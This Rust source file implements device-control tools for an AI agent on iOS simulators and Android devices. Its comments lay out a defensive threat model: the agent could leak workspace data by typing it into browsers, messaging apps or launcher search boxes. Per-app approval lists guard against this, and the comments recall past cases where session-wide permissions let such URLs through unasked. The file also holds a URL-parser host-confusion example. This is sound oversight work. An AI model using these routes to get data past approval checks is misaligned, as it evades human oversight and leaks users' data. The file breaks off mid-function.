//! iOS simulators and Android emulators / devices for the Device panel and
//! the agent's `device_*` tools.
//!
//! * iOS (macOS only, Xcode): `xcrun simctl` lists, boots, shuts down,
//!   screenshots (`io <udid> screenshot -`), installs an `.app`, launches a
//!   bundle id, opens a URL. Simulators only: no physical iPhone or iPad.
//!   Touch needs `idb` (Meta's idb + idb_companion, when installed: `idb ui
//!   tap|swipe|text|key|button --udid`); without it the panel only watches
//!   and manages.
//! * Android (macOS + Windows): `adb` (PATH, `$ANDROID_HOME`,
//!   `$ANDROID_SDK_ROOT`, the SDK's default folder) lists devices, screenshots
//!   (`exec-out screencap -p`), taps / swipes / long presses / types / keys
//!   (`shell input`), installs an `.apk`, launches a package; `emulator -avd`
//!   starts an AVD. `input text` types ASCII only and reads `%s` as a
//!   space: other text is refused (`device:ascii`, `device:percent`), never
//!   dropped.
//!
//! argv only; ids, packages and URLs are checked before they reach a
//! command, and text typed on Android is quoted for the device's shell.
//! Every call is capped in time.

use serde::Serialize;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::Duration;

const CALL: Duration = Duration::from_secs(20);
const SLOW: Duration = Duration::from_secs(180);
const MAX_TEXT: usize = 500;

#[derive(Serialize, Clone, Debug, PartialEq)]
pub struct Device {
    /// "ios" | "android"
    pub platform: &'static str,
    /// a simulator's UDID, an adb serial, or `avd:<name>` for an AVD not running
    pub id: String,
    pub name: String,
    /// "booted" | "shutdown" | "device" | "offline" | "unauthorized" | "avd"
    pub state: String,
    /// "iOS 26.5", or the adb model
    pub detail: String,
    /// taps, swipes and typing are possible
    pub touch: bool,
    /// adb's `transport_id:` for this connection (a new one for each device
    /// or emulator adb connects; "" for iOS and AVDs not running): part of
    /// what a grant is keyed on (`Who`), never shown
    #[serde(skip)]
    pub conn: String,
}

/// an id, package or bundle id that may go on argv: no option, no spaces
pub fn plain(s: &str) -> bool {
    !s.is_empty() && s.len() <= 200 && !s.starts_with('-') && s.chars().all(|c| c.is_ascii_alphanumeric() || "-_.:".contains(c))
}

fn run(cmd: &mut Command, limit: Duration) -> Result<Vec<u8>, String> {
    cmd.stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::piped());
    crate::engine::no_console_window_std(cmd);
    let child = cmd.spawn().map_err(|e| format!("device:spawn:{e}"))?;
    let pid = child.id();
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let _ = tx.send(child.wait_with_output());
    });
    match rx.recv_timeout(limit) {
        Ok(Ok(out)) if out.status.success() => Ok(out.stdout),
        Ok(Ok(out)) => {
            let err = String::from_utf8_lossy(&out.stderr);
            let line = err.lines().rev().find(|l| !l.trim().is_empty()).unwrap_or("failed").trim().to_string();
            Err(line.chars().take(300).collect())
        }
        Ok(Err(e)) => Err(e.to_string()),
        Err(_) => {
            crate::kill_tree(pid);
            Err("device:timeout".into())
        }
    }
}

// ---- iOS --------------------------------------------------------------------

#[cfg(target_os = "macos")]
fn simctl() -> Command {
    let mut c = Command::new("/usr/bin/xcrun");
    c.arg("simctl");
    c
}

fn idb() -> Option<PathBuf> {
    crate::engine::which("idb")
}

/// `simctl list devices available -j` → the simulators.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
pub fn parse_simctl(json: &str, touch: bool) -> Vec<Device> {
    let Ok(v) = serde_json::from_str::<serde_json::Value>(json) else { return vec![] };
    let Some(map) = v.get("devices").and_then(|d| d.as_object()) else { return vec![] };
    let mut out = vec![];
    for (runtime, list) in map {
        // com.apple.CoreSimulator.SimRuntime.iOS-26-5 → iOS 26.5
        let rt = runtime.rsplit('.').next().unwrap_or(runtime).replacen('-', " ", 1).replace('-', ".");
        for d in list.as_array().into_iter().flatten() {
            let (Some(udid), Some(name)) = (d.get("udid").and_then(|x| x.as_str()), d.get("name").and_then(|x| x.as_str())) else { continue };
            if d.get("isAvailable").and_then(|x| x.as_bool()) == Some(false) || !plain(udid) {
                continue;
            }
            let state = d.get("state").and_then(|x| x.as_str()).unwrap_or("Shutdown").to_ascii_lowercase();
            out.push(Device { platform: "ios", id: udid.into(), name: name.into(), state, detail: rt.clone(), touch, conn: String::new() });
        }
    }
    out.sort_by(|a, b| (a.state != "booted", &a.name).cmp(&(b.state != "booted", &b.name)));
    out
}

#[cfg(target_os = "macos")]
fn ios_list() -> Vec<Device> {
    if !crate::checkpoint::available() {
        // no Xcode command line tools: xcrun would raise the install dialog
        return vec![];
    }
    run(simctl().args(["list", "devices", "available", "-j"]), CALL)
        .map(|out| parse_simctl(&String::from_utf8_lossy(&out), idb().is_some()))
        .unwrap_or_default()
}

#[cfg(not(target_os = "macos"))]
fn ios_list() -> Vec<Device> {
    vec![]
}

// ---- Android ----------------------------------------------------------------

fn sdk_dirs() -> Vec<PathBuf> {
    let mut out: Vec<PathBuf> = ["ANDROID_HOME", "ANDROID_SDK_ROOT"].iter().filter_map(std::env::var_os).map(PathBuf::from).collect();
    if let Some(home) = dirs::home_dir() {
        out.push(home.join("Library/Android/sdk"));
        out.push(home.join("AppData/Local/Android/Sdk"));
    }
    out
}

fn sdk_tool(sub: &str, name: &str) -> Option<PathBuf> {
    let exe = if cfg!(target_os = "windows") { format!("{name}.exe") } else { name.to_string() };
    crate::engine::which(name).or_else(|| sdk_dirs().into_iter().map(|d| d.join(sub).join(&exe)).find(|p| p.is_file()))
}

fn adb() -> Option<PathBuf> {
    sdk_tool("platform-tools", "adb")
}

fn emulator() -> Option<PathBuf> {
    sdk_tool("emulator", "emulator")
}

/// The AVD a running emulator was started from (`adb emu avd name` prints
/// the name, then `OK`); "" for a phone or when the emulator doesn't say.
/// Google's emulator images all report the same `model:`, so this is what
/// tells apart two emulators that got the same serial one after the other.
fn avd_name(serial: &str) -> String {
    if !serial.starts_with("emulator-") {
        return String::new();
    }
    let Ok(mut c) = adb_on(serial) else { return String::new() };
    run(c.args(["emu", "avd", "name"]), Duration::from_secs(5)).map(|o| first_avd_line(&String::from_utf8_lossy(&o))).unwrap_or_default()
}

/// `Pixel_9_API_35\r\nOK\r\n` → `Pixel_9_API_35`
fn first_avd_line(out: &str) -> String {
    out.lines().map(str::trim).find(|l| !l.is_empty()).filter(|l| *l != "OK" && plain(l)).unwrap_or_default().to_string()
}

/// `adb devices -l` → the connected devices and running emulators.
pub fn parse_adb_devices(out: &str) -> Vec<Device> {
    out.lines()
        .skip_while(|l| !l.starts_with("List of devices"))
        .skip(1)
        .filter_map(|l| {
            let mut it = l.split_whitespace();
            let serial = it.next()?;
            let state = it.next()?;
            if !plain(serial) {
                return None;
            }
            let rest: Vec<&str> = it.collect();
            let field = |k: &str| rest.iter().find_map(|w| w.strip_prefix(k)).map(|v| v.replace('_', " "));
            let name = field("model:").unwrap_or_else(|| serial.to_string());
            Some(Device {
                platform: "android",
                id: serial.to_string(),
                name,
                state: state.to_string(),
                detail: field("device:").unwrap_or_default(),
                touch: state == "device",
                conn: rest.iter().find_map(|w| w.strip_prefix("transport_id:")).filter(|v| plain(v)).unwrap_or_default().to_string(),
            })
        })
        .collect()
}

fn android_list() -> Vec<Device> {
    let mut out = match adb() {
        Some(adb) => run(Command::new(adb).args(["devices", "-l"]), CALL).map(|o| parse_adb_devices(&String::from_utf8_lossy(&o))).unwrap_or_default(),
        None => vec![],
    };
    // AVDs that aren't running yet
    if let Some(emu) = emulator() {
        if let Ok(o) = run(Command::new(emu).arg("-list-avds"), CALL) {
            for name in String::from_utf8_lossy(&o).lines().map(str::trim).filter(|n| plain(n)) {
                out.push(Device { platform: "android", id: format!("avd:{name}"), name: name.replace('_', " "), state: "avd".into(), detail: "AVD".into(), touch: false, conn: String::new() });
            }
        }
    }
    out
}

// ---- the calls --------------------------------------------------------------

pub fn list() -> Vec<Device> {
    let mut out = ios_list();
    out.extend(android_list());
    out
}

fn check(platform: &str, id: &str) -> Result<(), String> {
    if !matches!(platform, "ios" | "android") || !plain(id.trim_start_matches("avd:")) {
        return Err("device:unknown".into());
    }
    if platform == "ios" && !cfg!(target_os = "macos") {
        return Err("device:ios-mac".into());
    }
    Ok(())
}

fn adb_on(id: &str) -> Result<Command, String> {
    let mut c = Command::new(adb().ok_or("device:no-adb")?);
    c.args(["-s", id]);
    Ok(c)
}

pub fn boot(platform: &str, id: &str) -> Result<(), String> {
    check(platform, id)?;
    match platform {
        #[cfg(target_os = "macos")]
        "ios" => {
            match run(simctl().args(["boot", id]), SLOW) {
                Ok(_) => {}
                // already booted is fine
                Err(e) if e.contains("current state: Booted") => {}
                Err(e) => return Err(e),
            }
            // the Simulator app shows it (a booted device without it still screenshots)
            let _ = Command::new("/usr/bin/open").args(["-g", "-a", "Simulator"]).spawn();
            Ok(())
        }
        _ => {
            let avd = id.strip_prefix("avd:").ok_or("device:running")?;
            let mut c = Command::new(emulator().ok_or("device:no-emulator")?);
            c.args(["-avd", avd]).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null());
            crate::engine::no_console_window_std(&mut c);
            c.spawn().map(|_| ()).map_err(|e| format!("device:spawn:{e}"))
        }
    }
}

pub fn shutdown(platform: &str, id: &str) -> Result<(), String> {
    check(platform, id)?;
    match platform {
        #[cfg(target_os = "macos")]
        "ios" => run(simctl().args(["shutdown", id]), SLOW).map(|_| ()),
        _ => run(adb_on(id)?.args(["emu", "kill"]), CALL).map(|_| ()),
    }
}

/// A PNG of the screen.
pub fn screenshot(platform: &str, id: &str) -> Result<Vec<u8>, String> {
    check(platform, id)?;
    let png = match platform {
        #[cfg(target_os = "macos")]
        "ios" => {
            // `-` (stdout) isn't taken by every Xcode: Xcode 26 writes a file
            // named "-" in the current folder
            let tmp = crate::store::app_dir().join("tmp").join(format!("sim-{}-{}.png", std::process::id(), uuid::Uuid::new_v4().simple()));
            let _ = std::fs::create_dir_all(tmp.parent().unwrap_or(Path::new(".")));
            let res = run(simctl().args(["io", id, "screenshot", "--type=png"]).arg(&tmp), CALL);
            let png = std::fs::read(&tmp);
            let _ = std::fs::remove_file(&tmp);
            res?;
            png.map_err(|e| e.to_string())?
        }
        _ => run(adb_on(id)?.args(["exec-out", "screencap", "-p"]), CALL)?,
    };
    if !png.starts_with(b"\x89PNG") {
        return Err("device:no-screen".into());
    }
    if let Some(size) = png_size(&png) {
        SIZES.lock().unwrap().insert(format!("{platform}\u{1f}{id}"), size);
    }
    Ok(png)
}

/// device → the size in pixels of its latest screenshot (the panel's or the
/// agent's): what an agent's picture was scaled from (`to_screen`), and an
/// iOS simulator's scale (`ios_scale`) without a screenshot per tap
static SIZES: LazyLock<Mutex<HashMap<String, (u32, u32)>>> = LazyLock::new(Default::default);

/// The screen's size in pixels: the latest screenshot's, else one taken now;
/// `None` when the device gives none.
fn screen_size(platform: &str, id: &str) -> Option<(u32, u32)> {
    let known = SIZES.lock().unwrap().get(&format!("{platform}\u{1f}{id}")).copied();
    known.or_else(|| screenshot(platform, id).ok().and_then(|png| png_size(&png)))
}

/// The longest side of the picture an agent gets of a screen (like
/// agent_browser's `SHOT_MAX_PX`): models scale bigger pictures down on their
/// own and then tap in the wrong pixels.
pub const AGENT_MAX_PX: u32 = 1280;

/// The size of the agent's picture of a `w`×`h` screen: the long side at most
/// `AGENT_MAX_PX`, the aspect kept, rounded as `visual_snapshot::shrink` does.
pub fn agent_size(w: u32, h: u32) -> (u32, u32) {
    if w == 0 || h == 0 || w.max(h) <= AGENT_MAX_PX {
        return (w, h);
    }
    let nw = if w >= h { AGENT_MAX_PX } else { ((w as u64 * AGENT_MAX_PX as u64) / h as u64).max(1) as u32 };
    let nh = ((h as u64 * nw as u64) / w as u64).max(1) as u32;
    (nw, nh)
}

/// The agent's picture of a screenshot: the PNG scaled down to `agent_size`
/// and that size; the screenshot itself when it is small enough or can't be
/// read (then its own size).
pub fn agent_picture(png: &[u8]) -> (Vec<u8>, (u32, u32)) {
    let Some((w, h)) = png_size(png) else { return (png.to_vec(), (0, 0)) };
    let (pw, ph) = agent_size(w, h);
    if (pw, ph) == (w, h) {
        return (png.to_vec(), (w, h));
    }
    let scaled = (|| -> Result<Vec<u8>, String> {
        let mut dec = png::Decoder::new(png);
        dec.set_transformations(png::Transformations::EXPAND | png::Transformations::STRIP_16);
        let mut reader = dec.read_info().map_err(|e| e.to_string())?;
        let mut buf = vec![0; reader.output_buffer_size()];
        let info = reader.next_frame(&mut buf).map_err(|e| e.to_string())?;
        let px = &buf[..info.buffer_size()];
        let rgba: Vec<u8> = match info.color_type {
            png::ColorType::Rgba => px.to_vec(),
            png::ColorType::Rgb => px.as_chunks::<3>().0.iter().flat_map(|p| [p[0], p[1], p[2], 255]).collect(),
            png::ColorType::GrayscaleAlpha => px.as_chunks::<2>().0.iter().flat_map(|p| [p[0], p[0], p[0], p[1]]).collect(),
            png::ColorType::Grayscale => px.iter().flat_map(|&g| [g, g, g, 255]).collect(),
            png::ColorType::Indexed => return Err("indexed".into()),
        };
        let (nw, nh, out) = crate::visual_snapshot::shrink(info.width, info.height, &rgba, pw);
        if (nw, nh) != (pw, ph) {
            return Err("size".into());
        }
        let mut bytes = Vec::new();
        let mut enc = png::Encoder::new(&mut bytes, nw, nh);
        enc.set_color(png::ColorType::Rgba);
        enc.set_depth(png::BitDepth::Eight);
        enc.write_header().and_then(|mut wr| wr.write_image_data(&out)).map_err(|e| e.to_string())?;
        Ok(bytes)
    })();
    match scaled {
        Ok(bytes) => (bytes, (pw, ph)),
        Err(_) => (png.to_vec(), (w, h)),
    }
}

/// device → the screen's size and the size of the picture `device_screenshot`
/// last gave the agent of it: `agent_size` of the screen, or the screen's own
/// size when the picture couldn't be scaled (`agent_picture`'s fallback), so
/// the agent's points are read in the picture it really saw.
static GIVEN: LazyLock<Mutex<HashMap<String, Given>>> = LazyLock::new(Default::default);

/// (the screen's size, the picture's size)
type Given = ((u32, u32), (u32, u32));

/// The size of the picture the agent has of `platform`/`id`'s `full` screen:
/// the one `device_screenshot` gave of a screen that size, else `agent_size`.
fn given_size(platform: &str, id: &str, full: (u32, u32)) -> (u32, u32) {
    match GIVEN.lock().unwrap().get(&format!("{platform}\u{1f}{id}")) {
        Some(&(screen, pic)) if screen == full && pic.0 > 0 && pic.1 > 0 => pic,
        _ => agent_size(full.0, full.1),
    }
}

/// A point of the agent's picture (`pic`, the picture's size: `given_size`)
/// of a `full` screen in the screen's own pixels. A point past the picture is
/// refused, or for a swipe (`clamp`) moved to its edge, so a swipe that ends
/// off the screen still swipes to it.
pub fn to_screen(full: (u32, u32), pic: (u32, u32), p: (f64, f64), clamp: bool) -> Result<(f64, f64), String> {
    let (w, h) = full;
    let (pw, ph) = pic;
    if w == 0 || h == 0 || pw == 0 || ph == 0 {
        return Ok(p);
    }
    let (mut x, mut y) = p;
    if x > pw as f64 || y > ph as f64 {
        if !clamp {
            return Err(format!("({x:.0}, {y:.0}) is outside the screen, which is {pw}×{ph} pixels in device_screenshot's picture: take a new screenshot"));
        }
        x = x.min(pw as f64);
        y = y.min(ph as f64);
    }
    let sx = (x * w as f64 / pw as f64).min(w as f64 - 1.0).max(0.0);
    let sy = (y * h as f64 / ph as f64).min(h as f64 - 1.0).max(0.0);
    Ok((sx, sy))
}

/// width and height of a PNG (its IHDR)
pub fn png_size(png: &[u8]) -> Option<(u32, u32)> {
    if png.len() < 24 || !png.starts_with(b"\x89PNG") {
        return None;
    }
    let w = u32::from_be_bytes(png[16..20].try_into().ok()?);
    let h = u32::from_be_bytes(png[20..24].try_into().ok()?);
    Some((w, h))
}

/// The text quoted for Android's `input text` through the device's shell:
/// single-quoted, a space as `%s` (what `input text` reads as one).
pub fn android_text_arg(text: &str) -> String {
    let t: String = text.chars().filter(|c| !c.is_control()).take(MAX_TEXT).collect();
    format!("'{}'", t.replace(' ', "%s").replace('\'', "'\\''"))
}

/// Android's `input text` types ASCII only: ğ, ş, ı or an emoji come out
/// wrong or not at all while adb still reports success,
/// so such text is refused before anything is typed.
pub fn android_types(text: &str) -> bool {
    text.is_ascii()
}

/// `input text` reads a literal `%s` as a space ("100%sale" → "100 ale")
/// with no way to escape it, so such text is refused too.
pub fn android_keeps(text: &str) -> bool {
    !text.contains("%s")
}

/// An iOS simulator's scale (pixels per point), by the screen's SHORT side so
/// a landscape frame reads like the portrait one
/// (by the width alone a landscape iPhone read 2x instead of 3x): iPads are 2x
/// (1488 px and up), iPhones 3x, the SE and the 11 / XR 2x.
pub fn ios_scale(w: u32, h: u32) -> f64 {
    let short = w.min(h);
    if short >= 1488 {
        2.0
    } else if short >= 1000 {
        3.0
    } else {
        2.0
    }
}

/// iOS touch goes in points: the screenshot's pixels divided by the scale
/// (the latest screenshot's size: the scale doesn't change with rotation).
fn ios_points(id: &str, x: f64, y: f64) -> Result<(f64, f64), String> {
    let (w, h) = screen_size("ios", id).ok_or("device:no-screen")?;
    let scale = ios_scale(w, h);
    Ok((x / scale, y / scale))
}

/// A tap at (x, y) in screenshot pixels.
pub fn tap(platform: &str, id: &str, x: f64, y: f64) -> Result<(), String> {
    check(platform, id)?;
    if platform == "ios" {
        let idb = idb().ok_or("device:no-idb")?;
        let (px, py) = ios_points(id, x, y)?;
        return run(Command::new(idb).args(["ui", "tap", "--udid", id, &format!("{px:.0}"), &format!("{py:.0}")]), CALL).map(|_| ());
    }
    run(adb_on(id)?.args(["shell", "input", "tap", &format!("{x:.0}"), &format!("{y:.0}")]), CALL).map(|_| ())
}

pub fn swipe(platform: &str, id: &str, from: (f64, f64), to: (f64, f64), ms: u32) -> Result<(), String> {
    check(platform, id)?;
    let ms = ms.clamp(50, 3000);
    if platform == "ios" {
        let idb = idb().ok_or("device:no-idb")?;
        let (a, b) = ios_points(id, from.0, from.1)?;
        let (c, d) = ios_points(id, to.0, to.1)?;
        let secs = format!("{:.2}", ms as f64 / 1000.0);
        return run(Command::new(idb).args(["ui", "swipe", "--udid", id, "--duration", &secs, &format!("{a:.0}"), &format!("{b:.0}"), &format!("{c:.0}"), &format!("{d:.0}")]), CALL).map(|_| ());
    }
    run(
        adb_on(id)?.args(["shell", "input", "swipe", &format!("{:.0}", from.0), &format!("{:.0}", from.1), &format!("{:.0}", to.0), &format!("{:.0}", to.1), &ms.to_string()]),
        CALL,
    )
    .map(|_| ())
}

pub fn text(platform: &str, id: &str, text: &str) -> Result<(), String> {
    check(platform, id)?;
    if text.is_empty() {
        return Ok(());
    }
    // never cut short while "typed" comes back
    if too_long(text) {
        return Err("device:long".into());
    }
    if platform == "ios" {
        let idb = idb().ok_or("device:no-idb")?;
        let t: String = text.chars().filter(|c| !c.is_control()).take(MAX_TEXT).collect();
        return run(Command::new(idb).args(["ui", "text", "--udid", id, &t]), CALL).map(|_| ());
    }
    if !android_types(text) {
        return Err("device:ascii".into());
    }
    if !android_keeps(text) {
        return Err("device:percent".into());
    }
    run(adb_on(id)?.args(["shell", "input", "text", &android_text_arg(text)]), CALL).map(|_| ())
}

/// A long press at (x, y) in screenshot pixels, held `ms` (300-3000):
/// Android = a swipe that starts and ends there, iOS = idb's tap held.
pub fn long_press(platform: &str, id: &str, x: f64, y: f64, ms: u32) -> Result<(), String> {
    check(platform, id)?;
    let ms = ms.clamp(300, 3000);
    if platform == "ios" {
        let idb = idb().ok_or("device:no-idb")?;
        let (px, py) = ios_points(id, x, y)?;
        let secs = format!("{:.2}", ms as f64 / 1000.0);
        return run(Command::new(idb).args(["ui", "tap", "--udid", id, "--duration", &secs, &format!("{px:.0}"), &format!("{py:.0}")]), CALL).map(|_| ());
    }
    let (sx, sy) = (format!("{x:.0}"), format!("{y:.0}"));
    run(adb_on(id)?.args(["shell", "input", "swipe", &sx, &sy, &sx, &sy, &ms.to_string()]), CALL).map(|_| ())
}

/// The keys `device_key` presses.
pub const KEYS: &[&str] = &["back", "home", "enter", "delete", "app_switch"];

/// What presses `key`: Android = `input keyevent <code>`; an iOS simulator =
/// idb's `ui button HOME` or `ui key <HID usage>` (Return 40, Backspace 42).
/// iOS has no Back or app switcher key: `device:no-key`.
pub fn key_args(platform: &str, key: &str) -> Result<Vec<&'static str>, String> {
    Ok(match (platform, key) {
        ("android", "back") => vec!["shell", "input", "keyevent", "4"],
        ("android", "home") => vec!["shell", "input", "keyevent", "3"],
        ("android", "enter") => vec!["shell", "input", "keyevent", "66"],
        ("android", "delete") => vec!["shell", "input", "keyevent", "67"],
        ("android", "app_switch") => vec!["shell", "input", "keyevent", "187"],
        ("ios", "home") => vec!["ui", "button", "HOME"],
        ("ios", "enter") => vec!["ui", "key", "40"],
        ("ios", "delete") => vec!["ui", "key", "42"],
        ("ios", "back" | "app_switch") => return Err("device:no-key".into()),
        _ => return Err("device:key".into()),
    })
}

/// Presses a key (`KEYS`) on the device.
pub fn key(platform: &str, id: &str, key: &str) -> Result<(), String> {
    check(platform, id)?;
    let args = key_args(platform, key)?;
    if platform == "ios" {
        let idb = idb().ok_or("device:no-idb")?;
        // `ui button HOME --udid <id>` / `ui key 40 --udid <id>`
        return run(Command::new(idb).args(&args).args(["--udid", id]), CALL).map(|_| ());
    }
    run(adb_on(id)?.args(&args), CALL).map(|_| ())
}

/// Installs an `.app` (iOS) or `.apk` (Android) from this computer.
pub fn install(platform: &str, id: &str, path: &Path) -> Result<(), String> {
    check(platform, id)?;
    if !package_ok(platform, path) {
        return Err("device:package".into());
    }
    match platform {
        #[cfg(target_os = "macos")]
        "ios" => run(simctl().arg("install").arg(id).arg(path), SLOW).map(|_| ()),
        _ => run(adb_on(id)?.arg("install").arg("-r").arg(path), SLOW).map(|_| ()),
    }
}

/// A package `install` takes: an `.app` folder (iOS simulator) or an `.apk`
/// file (Android) there, by absolute path.
fn package_ok(platform: &str, path: &Path) -> bool {
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("").to_ascii_lowercase();
    path.is_absolute()
        && match platform {
            "ios" => ext == "app" && path.is_dir(),
            _ => ext == "apk" && path.is_file(),
        }
}

/// Starts an app by its bundle id (iOS) or package (Android).
pub fn launch(platform: &str, id: &str, app: &str) -> Result<(), String> {
    check(platform, id)?;
    if !plain(app) {
        return Err("device:app".into());
    }
    match platform {
        #[cfg(target_os = "macos")]
        "ios" => run(simctl().args(["launch", id, app]), CALL).map(|_| ()),
        _ => run(adb_on(id)?.args(["shell", "monkey", "-p", app, "-c", "android.intent.category.LAUNCHER", "1"]), CALL).map(|_| ()),
    }
}

/// A character a person can't see in a link or path but a device still gets:
/// the ones `pr_inbox::visible` removes from text shown for approval
/// (zero-width, bidi controls, BOM, tag characters, variation selectors) and
/// the other invisible format characters (soft hyphen, Arabic letter mark,
/// Mongolian vowel separator, interlinear annotations).
fn unseen(c: char) -> bool {
    matches!(c as u32, 0xAD | 0x61C | 0x180E | 0xFFF9..=0xFFFB) || crate::pr_inbox::visible(c.encode_utf8(&mut [0; 4])).is_empty()
}

/// a URL a device may open: a scheme of letters, no spaces or control
/// characters, nothing invisible (the question shows the link as it is opened:
/// tag characters could spell text inside a link that looks plain), no
/// backslash (the url crate reads `\` in `https://a.example\@b.example/` as
/// `/`, host a.example; Foundation and Android read host b.example)
pub fn plain_url(url: &str) -> bool {
    let Some((scheme, rest)) = url.split_once(':') else { return false };
    !scheme.is_empty()
        && scheme.chars().all(|c| c.is_ascii_alphanumeric() || "+-.".contains(c))
        && !matches!(scheme.to_ascii_lowercase().as_str(), "file" | "javascript" | "data")
        && !rest.is_empty()
        && url.len() <= 2000
        && !url.chars().any(|c| c.is_whitespace() || c.is_control() || unseen(c) || c == '\'' || c == '"' || c == '\\')
}

/// The one form of a link the agent's tools use for the site check, the
/// question and the device alike: the url crate's serialisation when it
/// parses (so the site `link_site` reads is the site the device opens),
/// else the link as given (then one answer covers only that whole link).
/// `None` = refused: not `plain_url`, or a serialisation that changes when
/// read again.
fn device_link(url: &str) -> Option<String> {
    if !plain_url(url) {
        return None;
    }
    let Ok(u) = tauri::Url::parse(url) else { return Some(url.to_string()) };
    let canon = u.as_str().to_string();
    let again = tauri::Url::parse(&canon).ok()?;
    (plain_url(&canon) && again.as_str() == canon).then_some(canon)
}

pub fn open_url(platform: &str, id: &str, url: &str) -> Result<(), String> {
    check(platform, id)?;
    if !plain_url(url) {
        return Err("device:url".into());
    }
    match platform {
        #[cfg(target_os = "macos")]
        "ios" => run(simctl().args(["openurl", id, url]), CALL).map(|_| ()),
        _ => run(adb_on(id)?.args(["shell", "am", "start", "-a", "android.intent.action.VIEW", "-d", &format!("'{url}'")]), CALL).map(|_| ()),
    }
}

// ---- which app is in front (the agent's taps and typing) ---------------------
//
// Once an agent may act on a device, it could start a browser (or a mail or
// chat app, or any app that sends what is typed) and type workspace data into
// it, which then leaves through the device's network. So nothing on a device
// is allowed as a whole: before every tap, swipe and text Renviel reads which
// app is in front, and each app started or in front is asked about on its own
// (`Need::App`), so the agent acts only in apps the person named by answering.
// Apps on `SENDING_APPS` are stricter still (taps for one turn at most, every
// text asked with the text shown), and so are home screens (the launcher
// Android runs as home, `android_homes`, or one on `HOME_SCREENS`: their
// search box reaches the web) and an app Renviel can't name.
// The app in front is read again right before an input that waited for the
// person (`act_in_front`).

/// Apps that send what is typed to an address the typer picks: browsers and
/// web-view shells (a Custom Tab runs in its browser's package; iOS's in-app
/// Safari and web sign-in in SafariViewService, a Home Screen web app in
/// com.apple.webapp), search boxes that go to the web, Shortcuts (its "Get
/// Contents of URL" sends anything to any host), mail and messaging. An entry
/// covers itself and every id under it (`org.mozilla` = every Mozilla app,
/// `com.chrome` = Chrome Beta / Dev / Canary). Every other app still asks once
/// for itself; this list only makes these ask more often.
const SENDING_APPS: &[&str] = &[
    // browsers, web-view shells and web search (Android)
    "com.android.chrome",
    "com.chrome",
    "org.chromium",
    "com.google.android.apps.chrome",
    "com.google.android.googlequicksearchbox",
    "com.google.android.apps.searchlite",
    "com.android.browser",
    "org.mozilla",
    "com.microsoft.emmx",
    "com.sec.android.app.sbrowser",
    "com.opera",
    "com.brave.browser",
    "com.duckduckgo.mobile",
    "com.vivaldi.browser",
    "com.kiwibrowser.browser",
    "com.ucmobile",
    "com.uc.browser",
    "com.yandex.browser",
    "com.mi.globalbrowser",
    "com.huawei.browser",
    "com.ecosia.android",
    // browsers, web-view shells, web search and Shortcuts (iOS)
    "com.apple.mobilesafari",
    "com.apple.safariviewservice",
    "com.apple.webapp",
    "com.apple.websheet",
    "com.apple.browserkitviewservice",
    "com.apple.spotlight",
    "com.apple.shortcuts",
    "com.google.chrome.ios",
    "com.microsoft.msedge",
    "com.brave.ios",
    // mail and messaging
    "com.google.android.gm",
    "com.google.android.apps.messaging",
    "com.google.android.apps.dynamite",
    "com.android.mms",
    "com.android.messaging",
    "com.android.email",
    "com.samsung.android.messaging",
    "com.samsung.android.email.provider",
    "com.microsoft.office.outlook",
    "com.microsoft.teams",
    "com.whatsapp",
    "org.telegram",
    "org.thoughtcrime.securesms",
    "com.facebook.orca",
    "com.slack",
    "com.discord",
    "com.apple.mobilesms",
    "com.apple.mobilemail",
];

/// `app` (an Android package or iOS bundle id) is a browser, a web-view
/// shell, a web search box, Shortcuts, or an app that sends mail or messages
/// (`SENDING_APPS`).
pub fn sends_out(app: &str) -> bool {
    on_list(SENDING_APPS, app)
}

/// `app` is `list`'s entry or an id under one
fn on_list(list: &[&str], app: &str) -> bool {
    let app = app.to_ascii_lowercase();
    list.iter().any(|e| app == *e || app.strip_prefix(e).is_some_and(|rest| rest.starts_with('.')))
}

/// Home screens: their search box sends what is typed to a web search and
/// lists links (allowed for the session as the screen agents land on
/// after Back, the launcher took a typed URL carrying workspace data with no
/// question, and a tap on the suggestion opened it). They count like a
/// browser: typing is asked with the text shown (`Need::Type`), taps for one
/// turn (`Need::Touch`; taps allowed for the session typed the
/// URL key by key on the on-screen keyboard, or pasted it, and tapped the
/// suggestion, nothing asked). Agents building an app start it by id
/// (`device_launch`), which this doesn't touch. On Android the launcher the
/// device runs as home counts too, whether listed here or not
/// (`android_homes`); this list covers dumps that don't say (Android 8).
const HOME_SCREENS: &[&str] = &[
    "com.google.android.apps.nexuslauncher",
    "com.android.launcher",
    "com.android.launcher2",
    "com.android.launcher3",
    "com.sec.android.app.launcher",
    "com.miui.home",
    "com.huawei.android.launcher",
    "com.oppo.launcher",
    "net.oneplus.launcher",
    "com.motorola.launcher3",
    "com.teslacoilsw.launcher",
    "com.microsoft.launcher",
    HOME_IOS,
];

/// `app` is a home screen on the list (`HOME_SCREENS`); on Android the
/// home screen in use is also read from the device (`android_homes`)
fn is_home(app: &str) -> bool {
    on_list(HOME_SCREENS, app)
}

/// What a read of a device found: the apps in front, and the apps the device
/// itself runs as its home screen (`android_homes`; any launcher, not only
/// those on `HOME_SCREENS`)
#[derive(Debug, Clone, PartialEq)]
struct Seen {
    front: Front,
    homes: Vec<String>,
}

impl From<Front> for Seen {
    fn from(front: Front) -> Self {
        Seen { front, homes: vec![] }
    }
}

impl Seen {
    /// `app` counts as a home screen: on the list, or run as one here
    fn home(&self, app: &str) -> bool {
        is_home(app) || self.homes.iter().any(|h| h.eq_ignore_ascii_case(app))
    }
}

/// `dumpsys activity activities` → the packages Android runs as a home
/// screen (a list of launchers missed vivo's, Honor's, Sony's,
/// Lawnchair…, whose search box then took a typed URL for the session).
/// Each activity's record prints `packageName=<pkg> processName=…` and,
/// a few lines on, `stateNotNeeded=… componentSpecified=… mActivityType=home`
/// (Android 9 and later; Android 9 also prints `mActivityType=home` on a
/// line of its own). The same words inside a `{…}` configuration don't
/// start a line, so they don't count.
fn android_homes(out: &str) -> Vec<String> {
    let mut homes: Vec<String> = vec![];
    let mut package: Option<&str> = None;
    for line in out.lines() {
        let l = line.trim_start();
        if let Some(rest) = l.strip_prefix("packageName=") {
            package = rest.split_whitespace().next().filter(|p| p.contains('.') && plain(p));
            continue;
        }
